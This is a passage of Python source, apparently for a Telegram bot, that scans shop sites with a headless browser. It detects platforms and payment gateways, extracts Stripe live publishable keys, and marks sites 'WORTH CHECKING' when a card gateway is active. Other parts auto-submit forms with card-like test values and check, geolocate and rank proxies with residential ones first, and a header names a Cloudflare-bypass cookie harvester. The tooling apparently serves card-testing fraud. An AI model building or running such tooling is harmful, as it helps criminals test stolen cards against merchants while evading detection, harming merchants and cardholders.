                results.append({
                    "url": url,
                    "gateway": detect_gateway(url),
                    "status": "error",
                    "body": str(exc),
                })
    return results


def format_testapi_results(base_url: str, results: list[Dict[str, str]]) -> str:
    if not results:
        return f"No endpoints discovered from {base_url}."
    lines = [f"Tested endpoints from {base_url}:\n"]
    for item in results[:10]:
        lines.append(f"Gateway/URL: {item['gateway']} | {item['url']}")
        lines.append(f"Status: {item['status']}")
        lines.append(f"Response: {item['body']}\n")
    if len(results) > 10:
        lines.append(f"... and {len(results)-10} more endpoints discovered")
    return "\n".join(lines)


def perform_testapi(target_arg: str, chat_id: Optional[int] = None, send_msg_func=None) -> str:
    """
    Lightning-fast Playwright deep scan with forced non-blocking timeouts 
    and instant platform/gateway verdict reporting.
    """
    target_arg = target_arg.strip()
    if not target_arg:
        msg = "⚠️ Please provide a target URL, e.g., `/testapi https://example.com`"
        logger.warning(msg)
        return msg
        
    if target_arg.startswith("{"):
        try:
            parsed_json = json.loads(target_arg)
            target_arg = parsed_json.get("BASE_URL", "")
        except Exception:
            match = re.search(r'"BASE_URL"\s*:\s*"(.*?)"', target_arg)
            if match:
                target_arg = match.group(1)

    normalized = normalize_url(target_arg)
    if not normalized:
        err_msg = f"⚠️ Invalid target URL provided: `{target_arg}`"
        logger.error(err_msg)
        return err_msg

    print(f"\n[TestAPI Playwright] 🚀 Launching fast scan on: {normalized}")
    logger.info(f"[TestAPI Playwright] Launching fast scan on: {normalized}")
    
    if chat_id and send_msg_func:
        send_msg_func(chat_id, f"🌐 **[Playwright Scan]** Analyzing `{normalized}`...\n⏳ Status: *Inspecting DOM & network requests...*")

    intercepted_requests = set()
    discovered_pks = set()
    rendered_html = ""
    scanned_subpages = 1

    try:
        with sync_playwright() as p:
            browser = p.chromium.launch(headless=True)
            context = browser.new_context(
                user_agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36"
            )
            page = context.new_page()

            def handle_request(request):
                url = request.url
                intercepted_requests.add(url)
                if any(k in url.lower() for k in ["stripe", "checkout", "cart", "payment", "wc-ajax"]):
                    print(f"[Network Intercept] {url}")

            page.on("request", handle_request)

            print(f"[TestAPI Playwright] 🌐 Loading page...")
            page.goto(normalized, timeout=20000, wait_until="domcontentloaded")
            page.evaluate("window.scrollTo(0, document.body.scrollHeight);")
            time.sleep(1.5)

            rendered_html = page.content()

            # Quick check for checkout link
            checkout_links = page.locator("a[href*='checkout'], a[href*='cart']")
            if checkout_links.count() > 0:
                try:
                    checkout_links.first.click(timeout=3000)
                    page.wait_for_load_state("domcontentloaded", timeout=5000)
                    rendered_html += "\n" + page.content()
                    scanned_subpages += 1
                except Exception:
                    pass

            browser.close()

        print(f"[TestAPI Playwright] ✅ Browser inspection done. Evaluating platform & gateways...")

        # 🌟 INSTANT PLATFORM & GATEWAY EVALUATION
# 🌟 STRICT GATEWAY & PLATFORM DETECTOR
        combined_text = (rendered_html + " " + " ".join(intercepted_requests)).lower()
        
        detected_platform = []
        if "shopify" in combined_text or "cdn.shopify.com" in combined_text or "shopify.theme" in combined_text:
            detected_platform.append("Shopify")
        elif "woocommerce" in combined_text or "wc-ajax" in combined_text or "wp-content/plugins/woocommerce" in combined_text:
            detected_platform.append("WooCommerce")
        elif "magento" in combined_text:
            detected_platform.append("Magento")
        else:
            detected_platform.append("Custom / Unknown")
            
        detected_gateways = []
        # Check for genuine active Stripe elements or runtime network calls
        has_stripe_network = any("stripe.com" in req for req in intercepted_requests)
        has_stripe_script = "js.stripe.com/v3" in combined_text or len(discovered_pks) > 0
        if has_stripe_network or has_stripe_script:
            detected_gateways.append("Stripe (Active API/Script)")
            
        # Check for PayPal/Braintree
        if "paypal.com/sdk" in combined_text or "braintreegateway" in combined_text or any("paypal" in req for req in intercepted_requests):
            detected_gateways.append("PayPal / Braintree")
            
        # Check for COD
        if "cash on delivery" in combined_text or "cod" in combined_text or "cash-on-delivery" in combined_text:
            detected_gateways.append("Cash on Delivery (COD)")

        platform_str = ", ".join(detected_platform)
        gateway_str = ", ".join(detected_gateways) if detected_gateways else "None (Manual / COD Only)"

        # Strict Verdict: Only "WORTH CHECKING" if a real card gateway (like Stripe) or a usable API structure is found
        has_real_gateway = len(detected_gateways) > 0 and not ("Cash on Delivery (COD)" in gateway_str and len(detected_gateways) == 1)
        is_worth_it = has_real_gateway or len(discovered_pks) > 0
        
        verdict_str = "🟢 **WORTH CHECKING** (Active card gateway found)" if is_worth_it else "🔴 **SKIP THIS SITE** (No active card gateway / COD only)"

        print(f"[Verdict] Platform: {platform_str} | Gateway: {gateway_str} | Verdict: {'WORTH' if is_worth_it else 'SKIP'}")

        # Scan for PK keys
        pk_matches = re.findall(r'(pk_live_[0-9a-zA-Z]{20,})', combined_text)
        for pk in list(dict.fromkeys(pk_matches)):
            discovered_pks.add(pk)

        pk_list = list(discovered_pks)
        pk_report = f"🔑 **Stripe Live PK Keys:**\n" + ("\n".join([f"• `{pk}`" for pk in pk_list]) if pk_list else "None found") + "\n\n━━━━━━━━━━━━━━━━━━━━━━\n"

        # Fast-track endpoint analysis with a hard cap and strict timeout so it never freezes
        valid_candidates = set()
        parsed_base = urlparse(normalized)
        for req_url in intercepted_requests:
            if urlparse(req_url).netloc == parsed_base.netloc or "stripe.com" in req_url:
                if is_payment_api_candidate(req_url):
                    valid_candidates.add(req_url)

        for ep in discover_api_endpoints(normalized, rendered_html):
            valid_candidates.add(ep)

        final_candidates = list(valid_candidates)[:5] # Capped to top 5 to ensure instant execution
        print(f"[TestAPI Playwright] 📦 Testing {len(final_candidates)} endpoints with strict timeouts...")

        formatted_results = "No API endpoints tested or responded."
        if final_candidates:
            # Wrap endpoint testing with a safe iterator to prevent hanging
            results = []
            for ep in final_candidates:
                try:
                    session = _build_site_session()
                    r = session.get(ep, timeout=4, headers={"User-Agent": DEFAULT_SITE_CONFIG["USER_AGENT"]})
                    results.append((ep, r.status_code))
                except Exception:
                    results.append((ep, "Timeout/Error"))
            
            formatted_results = "📦 **Endpoint Statuses:**\n" + "\n".join([f"• `{ep}` ➔ Status: `{status}`" for ep, status in results])

        final_chat_report = (
            f"🎯 **PLAYWRIGHT SCAN VERDICT**\n\n"
            f"🌐 **Target:** `{normalized}`\n"
            f"⚡ {verdict_str}\n\n"
            f"  **Platform:** `{platform_str}`\n"
            f"💳 **Gateways:** `{gateway_str}`\n"
            f"📂 **Subpages Scanned:** `{scanned_subpages}`\n\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"{pk_report}"
            f"{formatted_results}\n\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"🤖 Bot By: @GuiltyUser"
        )
        return final_chat_report

    except Exception as exc:
        err_str = f"❌ Scan failed for {normalized}: {exc}"
        print(f"\n{err_str}\n")
        logger.error(err_str)
        return err_str

def get_probe_parameters() -> Dict[str, str]:
    config = load_api_links()
    if config.get("API_PROBE_URL"):
        return {"url": config["API_PROBE_URL"], "type": "custom"}
    if config.get("CHECKOUT_URL"):
        return {"url": config["CHECKOUT_URL"], "type": "checkout"}
    if config.get("BASE_URL"):
        return {"url": config["BASE_URL"], "type": "base"}
    return {"url": DEFAULT_SITE_CONFIG["BASE_URL"], "type": "base"}


def resolve_probe_url() -> str:
    return get_probe_parameters()["url"]


def _build_site_session() -> requests.Session:
    session = requests.Session()
    session.trust_env = False
    return session


def _perform_custom_health_check(check_url: str) -> str:
    session = _build_site_session()
    headers = {"User-Agent": DEFAULT_SITE_CONFIG["USER_AGENT"]}
    try:
        response = session.get(check_url, headers=headers, timeout=20, proxies={"http": None, "https": None})
        if 200 <= response.status_code < 400:
            return f"Custom probe passed ✅\nURL: {check_url}\nStatus: {response.status_code}\nResponse snippet: {response.text[:200]}"
        return f"Custom probe failed ❌\nURL: {check_url}\nStatus: {response.status_code}\nResponse snippet: {response.text[:200]}"
    except Exception as exc:
        return f"Custom probe failed ❌\nURL: {check_url}\nError: {exc}"


def _perform_site_health_check(checkout_url: str, card_num: Optional[str] = None, card_mm: Optional[str] = None, card_yy: Optional[str] = None, card_cvv: Optional[str] = None) -> str:
    return _perform_custom_health_check(checkout_url)


def check_api_status(url: Optional[str] = None) -> str:
    if url:
        return _perform_custom_health_check(url)
    probe = get_probe_parameters()
    if probe["type"] == "custom":
        return _perform_custom_health_check(probe["url"])
    if probe["type"] in {"checkout", "base"}:
        return _perform_site_health_check(probe["url"])
    return f"API not working ❌\nURL: {probe['url']}\nUnknown probe configuration."


def _is_valid_http_url(url: str) -> bool:
    try:
        parsed = urlparse((url or "").strip())
        return parsed.scheme in ("http", "https") and bool(parsed.netloc)
    except Exception:
        return False


def _sample_value_for_field(name: str, field_type: str = "text", placeholder: str = "", label: str = "") -> str:
    hint = f"{name} {field_type} {placeholder} {label}".lower()
    ftype = (field_type or "text").lower()

    if ftype in ("email",) or "email" in hint or "e-mail" in hint:
        return "testuser@example.com"
    if ftype in ("tel", "phone") or "phone" in hint or "mobile" in hint or "tel" in hint:
        return "+14155550199"
    if ftype in ("number",) or any(k in hint for k in ("amount", "zip", "postal", "age", "qty", "count", "cvv", "csc")):
        if "amount" in hint or "donation" in hint or "price" in hint:
            return "10.00"
        if "zip" in hint or "postal" in hint:
            return "30314"
        if "cvv" in hint or "csc" in hint or "cvc" in hint:
            return "123"
        return "1"
    if "card" in hint and ("num" in hint or "cc" in hint or "pan" in hint):
        return "4111111111111111"
    if "exp" in hint and ("month" in hint or "mm" in hint):
        return "12"
    if "exp" in hint and ("year" in hint or "yy" in hint):
        return "2028"
    if any(k in hint for k in ("first_name", "fname", "given")):
        return "Alex"
    if any(k in hint for k in ("last_name", "lname", "surname", "family")):
        return "Morgan"
    if "name" in hint:
        return "Alex Morgan"
    if any(k in hint for k in ("address", "street", "addr")):
        return "830 Westview Dr SW"
    if "city" in hint:
        return "Atlanta"
    if "state" in hint or "province" in hint:
        return "GA"
    if "country" in hint:
        return "US"
    if "url" in hint or "website" in hint:
        return "https://example.com"
    return "test_value"


def _extract_fillable_fields(html_text: str, base_url: str) -> Tuple[str, str, List[Dict[str, str]]]:
    target_url = base_url
    method = "POST"
    fields: List[Dict[str, str]] = []
    seen_names: Set[str] = set()

    form_match = re.search(r"<form\b([^>]*)>(.*?)</form>", html_text or "", flags=re.I | re.S)
    if form_match:
        form_attrs, container_html = form_match.group(1), form_match.group(2)
        action_m = re.search(r'\baction=["\']([^"\']*)["\']', form_attrs, flags=re.I)
        if action_m and action_m.group(1).strip():
            target_url = urljoin(base_url, action_m.group(1).strip())
        method_m = re.search(r'\bmethod=["\']([^"\']*)["\']', form_attrs, flags=re.I)
        if method_m and method_m.group(1).strip().upper() in ("GET", "POST"):
            method = method_m.group(1).strip().upper()
    else:
        container_html = html_text or ""

    for tag_match in re.finditer(r"<(input|textarea|select)\b([^>]*)>(?:(.*?)</\1>)?", container_html, flags=re.I | re.S):
        tag_name = tag_match.group(1).lower()
        attrs_raw = tag_match.group(2) or ""
        inner_html = tag_match.group(3) or ""

        def _attr(attr_name: str) -> str:
            m = re.search(rf'\b{attr_name}=["\']([^"\']*)["\']', attrs_raw, flags=re.I)
            return html.unescape(m.group(1)).strip() if m else ""

        ftype = (_attr("type") or ("textarea" if tag_name == "textarea" else "select" if tag_name == "select" else "text")).lower()
        if ftype in ("submit", "button", "reset", "image", "file"):
            continue

        name = _attr("name") or _attr("id")
        if not name or name in seen_names:
            continue
        seen_names.add(name)

        placeholder = _attr("placeholder")
        aria_label = _attr("aria-label")
        existing_val = _attr("value")

        if tag_name == "select":
            chosen = ""
            for opt_m in re.finditer(r"<option\b([^>]*)>(.*?)</option>", inner_html, flags=re.I | re.S):
                opt_attrs = opt_m.group(1) or ""
                opt_val_m = re.search(r'\bvalue=["\']([^"\']*)["\']', opt_attrs, flags=re.I)
                opt_txt = re.sub(r"<[^>]+>", "", opt_m.group(2) or "").strip()
                cand = html.unescape(opt_val_m.group(1)).strip() if opt_val_m else html.unescape(opt_txt)
                if cand:
                    chosen = cand
                    if re.search(r"\bselected\b", opt_attrs, flags=re.I):
                        break
            value = existing_val or chosen or "default"
        elif ftype in ("checkbox", "radio"):
            value = existing_val or "on"
        elif existing_val and ftype == "hidden":
            value = existing_val
        else:
            value = _sample_value_for_field(name, ftype, placeholder, aria_label)

        fields.append({"name": name, "type": ftype, "value": value})

    return target_url, method, fields


def _classify_response(resp: requests.Response) -> Tuple[str, str]:
    content_type = (resp.headers.get("Content-Type") or "unknown").split(";")[0].strip().lower()
    body = (resp.text or "").strip()

    if "json" in content_type or body.startswith("{") or body.startswith("["):
        try:
            parsed = json.loads(body)
            pretty = json.dumps(parsed, indent=2, ensure_ascii=False)
            return f"JSON ({resp.status_code})", pretty[:1200]
        except Exception:
            pass

    if "xml" in content_type or body.startswith("<?xml"):
        return f"XML ({resp.status_code})", body[:1200]

    if "html" in content_type or "<html" in body.lower() or "<!doctype html" in body.lower():
        title_m = re.search(r"<title[^>]*>(.*?)</title>", body, flags=re.I | re.S)
        title = re.sub(r"\s+", " ", html.unescape(title_m.group(1))).strip() if title_m else ""
        text_clean = re.sub(r"<[^>]+>", " ", body)
        text_clean = re.sub(r"\s+", " ", html.unescape(text_clean)).strip()
        summary = f"Title: {title or 'N/A'}\nText: {text_clean[:900]}"
        return f"HTML ({resp.status_code})", summary

    return f"{content_type or 'Text'} ({resp.status_code})", body[:1200]


def run_checkresponse(url: str, proxies: Optional[Dict[str, str]] = None, timeout: int = 20) -> str:
    clean_url = (url or "").strip()
    if not _is_valid_http_url(clean_url):
        return "❌ Invalid URL. Usage: /checkresponse https://example.com"

    session = _build_site_session()
    headers = {
        "User-Agent": load_api_config().get("USER_AGENT", DEFAULT_CONFIG["USER_AGENT"]),
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    }

    try:
        get_resp = session.get(clean_url, headers=headers, proxies=proxies, timeout=timeout, allow_redirects=True)
    except Exception as exc:
        return f"❌ Failed to load URL {clean_url}:\n{exc}"
    finally:
        pass

    submit_url, method, fields = _extract_fillable_fields(get_resp.text or "", get_resp.url or clean_url)

    if not fields:
        session.close()
        resp_type, preview = _classify_response(get_resp)
        return (
            f"🔎 URL: {clean_url}\n"
            f"📋 Fields Found: None (no fillable form inputs detected)\n"
            f"📦 Response Type: {resp_type}\n\n"
            f"{preview}"
        )

    payload = {f["name"]: f["value"] for f in fields}
    filled_summary = ", ".join(f"{f['name']}={f['value']}" for f in fields[:10])
    if len(fields) > 10:
        filled_summary += f" (+{len(fields) - 10} more)"

    try:
        if method == "GET":
            post_resp = session.get(
                submit_url,
                params=payload,
                headers=headers,
                proxies=proxies,
                timeout=timeout,
                allow_redirects=True,
            )
        else:
            post_resp = session.post(
                submit_url,
                data=payload,
                headers=headers,
                proxies=proxies,
                timeout=timeout,
                allow_redirects=True,
            )
    except Exception as exc:
        session.close()
        return (
            f"🔎 URL: {clean_url}\n"
            f"✍️ Filled ({len(fields)}): {filled_summary}\n"
            f"❌ Submit Error: {exc}"
        )
    finally:
        session.close()

    resp_type, preview = _classify_response(post_resp)
    return (
        f"🔎 URL: {clean_url}\n"
        f"➡️ Submitted To: {submit_url} ({method})\n"
        f"✍️ Filled Fields ({len(fields)}): {filled_summary}\n"
        f"📦 Returned Type: {resp_type}\n"
        f"🔗 Final URL: {post_resp.url}\n\n"
        f"{preview}"
    )

# ==============================================================================
# ACCOUNTS MANAGEMENT & CLOUDFLARE-BYPASS COOKIE HARVESTER MODULE
# ==============================================================================



def _extract_proxy_lines_from_reply(reply: Dict[str, Any]) -> List[str]:
    if not isinstance(reply, dict):
        return []
    if reply.get("document"):
        file_id = reply["document"].get("file_id", "")
        if file_id:
            info = requests.get(f"{API_URL}/getFile", params={"file_id": file_id}, timeout=15).json()
            fpath = info.get("result", {}).get("file_path", "")
            if fpath:
                content = requests.get(f"https://api.telegram.org/file/bot{BOT_TOKEN}/{fpath}", timeout=20).text
                return [ln.strip() for ln in content.splitlines() if ln.strip()]
    reply_text = reply.get("text") or reply.get("caption") or ""
    if reply_text.strip():
        return [ln.strip() for ln in reply_text.splitlines() if ln.strip()]
    return []


_PROXY_GEO_CACHE: Dict[str, str] = {}
_PROXY_GEO_LOCK = threading.Lock()



def _mask_proxy_for_display(proxy: str) -> str:
    if "@" in proxy and "://" in proxy:
        scheme, rest = proxy.split("://", 1)
        _, hostport = rest.rsplit("@", 1)
        return f"{scheme}://***@{hostport}"
    return proxy


def _fetch_proxy_location(ip_str: str) -> str:
    if not ip_str:
        return "Unknown"
    with _PROXY_GEO_LOCK:
        if ip_str in _PROXY_GEO_CACHE:
            return _PROXY_GEO_CACHE[ip_str]
    try:
        resp = requests.get(f"http://ip-api.com/json/{ip_str}", timeout=4)
        if resp.status_code == 200:
            data = resp.json()
            if data.get("status") == "success":
                city = data.get("city") or ""
                region = data.get("regionName") or ""
                country = data.get("country") or ""
                loc = ", ".join([p for p in (city, region, country) if p]) or "Unknown"
                with _PROXY_GEO_LOCK:
                    _PROXY_GEO_CACHE[ip_str] = loc
                return loc
    except Exception:
        pass
    return "Unknown"


def _slim_bar(current: int, total: int, width: int = 12) -> str:
    if total <= 0:
        return "░" * width
    pct = max(0.0, min(100.0, (current / total) * 100.0))
    filled = int(round((pct / 100.0) * width))
    return "█" * filled + "░" * (width - filled)


def _proxy_tier_priority(proxy_type: str) -> int:
    t = (proxy_type or "").lower()
    if "residential" in t or "isp" in t:
        return 0
    if "mobile" in t:
        return 1
    if "datacenter" in t:
        return 2
    return 3


PROXY_SCAN_EDIT_INTERVAL_SEC = 3.7
PROXY_SCAN_MAX_LISTED = 5


def _parse_any_proxy_line(raw: str) -> Optional[str]:
    if not raw:
        return None
    s = raw.replace("\ufeff", "").strip().strip('"').strip("'").rstrip(",").strip()
    if not s or s.startswith("#") or s.endswith(".pointto"):
        return None

    parsed_http = PROXY_MANAGER.parse_proxy(s)
    if parsed_http:
        return parsed_http

    scheme = PROXY_MANAGER.detect_proxy_scheme(s) or "http"
    if "://" in s:
        _, rest = s.split("://", 1)
    else:
        rest = s
    rest = rest.strip()
    if not rest:
        return None

    def _clean_hp(hp: str) -> Optional[Tuple[str, str]]:
        hp = hp.strip()
        if hp.startswith("["):
            if "]:" not in hp:
                return None
            h_part, p_part = hp.rsplit("]:", 1)
            h_clean, p_clean = (h_part + "]").strip(), p_part.strip()
        else:
            if ":" not in hp:
                return None
            h_clean, p_clean = hp.rsplit(":", 1)
            h_clean, p_clean = h_clean.strip(), p_clean.strip()
        if not h_clean or not p_clean.isdigit() or not (1 <= int(p_clean) <= 65535):
            return None
        return h_clean, str(int(p_clean))

    if "@" in rest:
        auth, hostport = rest.rsplit("@", 1)
        if ":" in auth:
            u, pw = auth.split(":", 1)
            hp_res = _clean_hp(hostport)
            if hp_res:
                return f"{scheme}://{u.strip()}:{pw.strip()}@{hp_res[0]}:{hp_res[1]}"
    else:
        parts = rest.split(":")
        if len(parts) == 4 and parts[1].strip().isdigit() and not parts[2].strip().isdigit():
            h, pt, u, pw = [x.strip() for x in parts]
            if h and 1 <= int(pt) <= 65535:
                return f"{scheme}://{u}:{pw}@{h}:{int(pt)}"
        hp_res = _clean_hp(rest)
        if hp_res:
            return f"{scheme}://{hp_res[0]}:{hp_res[1]}"
    return None


def _verify_and_save_proxies_worker(chat_id: int, raw_lines: List[str], user_id: int) -> None:
    expanded_lines: List[str] = []
    for entry in raw_lines or []:
        for sub_line in str(entry or "").splitlines():
            cleaned = sub_line.replace("\ufeff", "").strip()
            if cleaned:
                expanded_lines.append(cleaned)

    candidates: List[str] = []
    seen = set()
    skipped_lines: List[str] = []
    detected_counts: Dict[str, int] = {"http": 0, "https": 0, "socks4": 0, "socks5": 0}
    for line in expanded_lines:
        scheme = PROXY_MANAGER.detect_proxy_scheme(line)
        if scheme in detected_counts:
            detected_counts[scheme] += 1
        parsed = _parse_any_proxy_line(line)
        if parsed and parsed not in seen:
            seen.add(parsed)
            candidates.append(parsed)
        elif not parsed:
            skipped_lines.append(line)

    logger.info(
        "[ProxyAdd] raw_lines=%d expanded=%d parsed_unique=%d skipped=%d schemes=%s sample_skipped=%s",
        len(raw_lines or []),
        len(expanded_lines),
        len(candidates),
        len(skipped_lines),
        detected_counts,
        skipped_lines[:5],
    )

    if not candidates:
        send_message(chat_id, "⚠️ No valid proxies found to check.", user_id=user_id)
        return

    total = len(candidates)
    started_at = time.monotonic()
    status_msg_id = send_message(
        chat_id,
        "🌐 PROXY SCAN • STARTING\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"[{_slim_bar(0, total, 14)}] 0/{total} (0.0%)\n"
        "• Live: 0   • Dead: 0\n"
        "• Priority: Residential / ISP first",
        parse_mode=None,
        user_id=user_id,
    )

    live_records: List[Dict[str, Any]] = []
    dead_proxies: List[str] = []
    checked_count = 0
    recent_live_lines: List[str] = []
    state_lock = threading.Lock()
    last_edit_ts = 0.0

    def _render_progress(current_proxy: str, current_status: str) -> str:
        elapsed = max(0.1, time.monotonic() - started_at)
        speed = checked_count / elapsed if checked_count > 0 else 0.0
        pct = (checked_count / total * 100.0) if total > 0 else 0.0
        eta_sec = int((total - checked_count) / speed) if speed > 0.05 and checked_count < total else 0
        live_names = [r["proxy"] for r in live_records]

        if live_records:
            fastest_rec = min(live_records, key=lambda x: x["ping_ms"])
            slowest_rec = max(live_records, key=lambda x: x["ping_ms"])
            fastest_str = f"{_mask_proxy_for_display(fastest_rec['proxy'])} ({fastest_rec['ping_ms']}ms • {fastest_rec['type']})"
            slowest_str = f"{_mask_proxy_for_display(slowest_rec['proxy'])} ({slowest_rec['ping_ms']}ms • {slowest_rec['type']})"
        else:
            fastest_str = "None yet"
            slowest_str = "None yet"

        recent_block = "\n".join(f"  {item}" for item in recent_live_lines[-5:]) if recent_live_lines else "  None yet"

        return (
            "🌐 PROXY SCAN • LIVE\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            f"[{_slim_bar(checked_count, total, 14)}] {checked_count}/{total} ({pct:.1f}%)\n"
            f"• Live: {len(live_records)}   • Dead: {len(dead_proxies)}\n"
            f"• Speed: {speed:.1f}/s   • Time: {elapsed:.1f}s   • ETA: {eta_sec}s\n"
            f"• Types: {proxy_type_summary(live_names)}\n\n"
            f"⚡ Fastest proxy : {fastest_str}\n"
            f"🐢 Slowest proxy: {slowest_str}\n\n"
            "🔎 Current Check\n"
            f"  Proxy: {_mask_proxy_for_display(current_proxy)}\n"
            f"  State: {current_status}\n\n"
            "✅ Recent Live\n"
            f"{recent_block}"
        )

    def _run_one(proxy: str) -> None:
        nonlocal checked_count, last_edit_ts
        current_disp = _mask_proxy_for_display(proxy)
        is_live = False
        exit_ip = ""
        loc = "Unknown"
        ping_ms = 0
        p_type = "Unknown"
        flag = "🌐"

        try:
            _pace_proxy_connection()
            ok, ip_val, loc_val, reported_ms, type_val, flag_val = _check_proxy_fast(proxy)
            is_live = bool(ok)
            exit_ip = ip_val or ""
            loc = loc_val or "Unknown"
            ping_ms = reported_ms if reported_ms and reported_ms > 0 else 0
            p_type = type_val or "Unknown"
            flag = flag_val or "🌐"
        except Exception as exc:
            logger.warning("[ProxyCheck] Error checking %s: %s", current_disp, exc)
            is_live = False

        with state_lock:
            checked_count += 1
            if is_live:
                rec = {
                    "proxy": proxy,
                    "ip": exit_ip,
                    "loc": loc,
                    "country": loc,
                    "type": p_type,
                    "ping_ms": ping_ms,
                    "flag": flag,
                    "tier_rank": _proxy_tier_priority(p_type),
                }
                live_records.append(rec)
                ip_part = f" ({exit_ip})" if exit_ip else ""
                recent_live_lines.append(f"• {flag} {current_disp} • {p_type} • {ping_ms}ms{ip_part}")
                status_label = f"Live ({p_type}, {ping_ms}ms)"
            else:
                dead_proxies.append(proxy)
                status_label = "Dead / Unreachable"

            now = time.monotonic()
            if status_msg_id and checked_count < total and (checked_count == 1 or now - last_edit_ts >= PROXY_SCAN_EDIT_INTERVAL_SEC):
                last_edit_ts = now
                CHAT_EXECUTOR.submit(
                    edit_message_text,
                    chat_id,
                    status_msg_id,
                    _render_progress(proxy, status_label),
                    None,
                )

    workers = min(max(PROXY_CHECK_WORKERS, 10), max(1, total))
    with ThreadPoolExecutor(max_workers=workers) as pool:
        futures = [pool.submit(_run_one, p) for p in candidates]
        for fut in as_completed(futures):
            try:
                fut.result()
            except Exception:
                pass

    try:
        ranked_records = sorted(
            live_records,
            key=lambda item: (item["tier_rank"], item["ping_ms"]),
        )

        # 1. Collect all proxies that passed this live check
        verified_live_list: List[str] = []
        verified_live_set = set()
        for rec in ranked_records:
            p = rec.get("proxy")
            if p and p not in verified_live_set:
                verified_live_set.add(p)
                verified_live_list.append(p)

        # 2. Collect all proxies that failed this check (never exclude them via pre-existing live set)
        scanned_dead_list: List[str] = []
        scanned_dead_set = set()
        for p in dead_proxies:
            parsed_d = _parse_any_proxy_line(p) or str(p).strip()
            if parsed_d and parsed_d not in verified_live_set and parsed_d not in scanned_dead_set:
                scanned_dead_set.add(parsed_d)
                scanned_dead_list.append(parsed_d)

        # 3. Merge into proxies_dead.txt
        existing_dead: List[str] = []
        existing_dead_set = set()
        if PROXIES_DEAD_FILE.exists():
            for line in PROXIES_DEAD_FILE.read_text(encoding="utf-8", errors="ignore").splitlines():
                parsed_d = _parse_any_proxy_line(line) or line.strip()
                if parsed_d and parsed_d not in verified_live_set and parsed_d not in existing_dead_set:
                    existing_dead_set.add(parsed_d)
                    existing_dead.append(parsed_d)
        for p in scanned_dead_list:
            if p not in existing_dead_set:
                existing_dead_set.add(p)
                existing_dead.append(p)

        # 4. Keep only verified live proxies + any untouched proxies not in scanned_dead_set
        scanned_set = verified_live_set | scanned_dead_set
        prior_untouched: List[str] = []
        seen_prior = set()
        for src_file in (PROXIES_FILE, PROXIES_LIVE_FILE):
            if src_file.exists():
                for existing_line in src_file.read_text(encoding="utf-8", errors="ignore").splitlines():
                    parsed_old = _parse_any_proxy_line(existing_line) or existing_line.strip()
                    if (
                        parsed_old
                        and parsed_old not in scanned_set
                        and parsed_old not in existing_dead_set
                        and parsed_old not in verified_live_set
                        and parsed_old not in seen_prior
                    ):
                        seen_prior.add(parsed_old)
                        prior_untouched.append(parsed_old)

        clean_db_live: List[str] = verified_live_list + prior_untouched
        live_only_set = verified_live_set
        removed_dead_count = len(scanned_dead_list)

        with PROXY_MANAGER._lock:
            PROXY_MANAGER._proxies = list(clean_db_live)
            PROXY_MANAGER._cooldowns = {
                k: v for k, v in PROXY_MANAGER._cooldowns.items() if k not in existing_dead_set
            }
            PROXY_MANAGER._cursor = 0

        db_text = "\n".join(clean_db_live) + ("\n" if clean_db_live else "")
        r2_write_text("data/proxies.txt", db_text, dest_local=PROXIES_FILE)
        r2_write_text("data/proxies_live.txt", db_text, dest_local=PROXIES_LIVE_FILE)
        r2_write_text(
            "data/proxies_dead.txt",
            "\n".join(existing_dead) + ("\n" if existing_dead else ""),
            dest_local=PROXIES_DEAD_FILE,
        )

        now_live_in_db = len(clean_db_live)
        total_elapsed = round(max(0.1, time.monotonic() - started_at), 2)
        survival_pct = (len(live_only_set) / total * 100.0) if total > 0 else 0.0
        res_count = sum(1 for r in ranked_records if r["tier_rank"] == 0)

        if ranked_records:
            fastest_item = min(ranked_records, key=lambda x: x["ping_ms"])
            slowest_item = max(ranked_records, key=lambda x: x["ping_ms"])
            fastest_line = f"{fastest_item['flag']} {_mask_proxy_for_display(fastest_item['proxy'])} • {fastest_item['ping_ms']}ms • {fastest_item['type']}"
            slowest_line = f"{slowest_item['flag']} {_mask_proxy_for_display(slowest_item['proxy'])} • {slowest_item['ping_ms']}ms • {slowest_item['type']}"

            listed_lines: List[str] = []
            for idx, rec in enumerate(ranked_records[:PROXY_SCAN_MAX_LISTED], start=1):
                listed_lines.append(
                    f"{idx:02d}. {rec['flag']} {_mask_proxy_for_display(rec['proxy'])} | {rec['type']} | {rec['ping_ms']}ms"
                )
            if len(ranked_records) > PROXY_SCAN_MAX_LISTED:
                listed_lines.append(f"... +{len(ranked_records) - PROXY_SCAN_MAX_LISTED} more saved in proxies.txt")
            proxy_list_block = "\n".join(listed_lines)
        else:
            fastest_line = "None"
            slowest_line = "None"
            proxy_list_block = "No live proxies found."

        final_report = (
            "✅ PROXY SCAN • COMPLETE\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            f"• Tested: {total} ({survival_pct:.1f}% live)\n"
            f"• Live Checked: {len(live_only_set)}   • Dead Checked: {removed_dead_count}\n"
            f"• Residential/ISP: {res_count}   • Time: {total_elapsed}s\n"
            f"removed dead proxies : {removed_dead_count}\n"
            f"now live proxies in DB:{now_live_in_db}\n\n"
            f"⚡ Fastest proxy : {fastest_line}\n"
            f"🐢 Slowest proxy: {slowest_line}\n\n"
            "📋 Proxies (Residential Preferred)\n"
            f"{proxy_list_block}"
        )

        delivered = False
        if status_msg_id:
            delivered = edit_message_text(chat_id, status_msg_id, final_report[:4000], parse_mode=None)
        if not delivered:
            send_message(chat_id, final_report[:4000], parse_mode=None, user_id=user_id)
    except Exception as finalize_exc:
        logger.error("[ProxyScan] Finalize error after %d/%d checks: %s", checked_count, total, finalize_exc)
        fallback_done_msg = (
            f"✅ PROXY SCAN • COMPLETE (Partial Summary)\n"
            f"• Checked: {checked_count}/{total} | Live: {len(live_records)} | Dead: {len(dead_proxies)}"
        )
        if status_msg_id and not edit_message_text(chat_id, status_msg_id, fallback_done_msg, parse_mode=None):
            send_message(chat_id, fallback_done_msg, parse_mode=None, user_id=user_id)
        elif not status_msg_id:
            send_message(chat_id, fallback_done_msg, parse_mode=None, user_id=user_id)



def is_proxy_group(chat_id: Any) -> bool:
    allowed = {
        str(DEFAULT_CONFIG.get("GROUP_CHAT_ID", "")),
